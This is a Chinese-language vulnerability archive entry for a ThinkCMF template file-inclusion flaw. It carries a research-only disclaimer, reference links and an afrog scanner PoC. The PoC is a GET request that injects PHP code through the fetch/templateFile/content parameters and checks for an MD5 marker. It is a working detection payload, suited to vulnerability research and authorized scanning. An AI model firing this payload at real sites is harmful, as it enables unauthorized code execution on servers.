---
title: 'thinkcmf-file-include: thinkCMF 文件包含'
cve: ''
severity: 高危
type: ''
vendor: ''
product: thinkCMF
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkcmf-file-include.yaml
biupoc_url: https://poc.biu.life/ti/Nap_9eLulzh2Luig41_BfktD2-U8gMIEXddE91swSyKs_BaUDVVhTBx6XeyYRZukn3tVa8BY6cNv2u-MkbPYPOyBlg
references:
- https://www.cnblogs.com/0daybug/p/11790619.html
- https://exp1orer.github.io/2020/11/23/THINKCMFX-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://github.com/slowmistio/poc-2/blob/master/ThinkCMF%E6%BC%8F%E6%B4%9E%E5%85%A8%E9%9B%86%E5%92%8C.md
- https://cloud.tencent.com/developer/article/1822084
- https://zhuanlan.zhihu.com/p/231554495
- https://blog.csdn.net/YouthBelief/article/details/124682093
- https://www.cnblogs.com/zpchcbd/p/11949672.html
- https://forum.90sec.com/t/topic/581
- https://cloud.tencent.com/developer/article/1533949
- https://github.com/jas502n/ThinkCMF_getshell
- https://mrxn.net/Infiltration/642.html
- https://www.cnblogs.com/sunny11/p/14742309.html
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-lfi.html
---

# thinkcmf-file-include: thinkCMF 文件包含

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Nap_9eLulzh2Luig41_BfktD2-U8gMIEXddE91swSyKs_BaUDVVhTBx6XeyYRZukn3tVa8BY6cNv2u-MkbPYPOyBlg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：thinkCMF
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

在受影响的版本中,可通过漏洞实现任意文件写入或任意代码执行影响版本:thinkCMFX 1.6.0-2.2.3

## PoC

```yaml
id: thinkcmf-file-include

info:
  name: thinkCMF 文件包含
  author: rain
  severity: critical
  description: |
    在受影响的版本中,可通过漏洞实现任意文件写入或任意代码执行
    影响版本:
      thinkCMFX 1.6.0-2.2.3
  reference:
    - https://www.thinkcmf.com/

rules:
  r0:
    request:
      method: GET
      path: /?a=fetch&templateFile=public/index&prefix="&content=die(@md5(thinkcmf))
      headers:
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:104.0) Gecko/20100101 Firefox/104.0
    expression: response.status == 200 && "3bedf9f6e16de1cb5403356aaa7bec38".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_thinkcmf-file-include-thinkcmf-文件包含.yaml`](../../pocs/2025/2025_thinkcmf-file-include-thinkcmf-文件包含.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkcmf-file-include.yaml
- https://www.cnblogs.com/0daybug/p/11790619.html
- https://exp1orer.github.io/2020/11/23/THINKCMFX-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E5%8C%85%E5%90%AB%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0/
- https://github.com/slowmistio/poc-2/blob/master/ThinkCMF%E6%BC%8F%E6%B4%9E%E5%85%A8%E9%9B%86%E5%92%8C.md
- https://cloud.tencent.com/developer/article/1822084
- https://zhuanlan.zhihu.com/p/231554495
- https://blog.csdn.net/YouthBelief/article/details/124682093
- https://www.cnblogs.com/zpchcbd/p/11949672.html
- https://forum.90sec.com/t/topic/581
- https://cloud.tencent.com/developer/article/1533949
- https://github.com/jas502n/ThinkCMF_getshell
- https://mrxn.net/Infiltration/642.html
- https://www.cnblogs.com/sunny11/p/14742309.html
- https://beaglesecurity.com/blog/vulnerability/thinkcmf-lfi.html
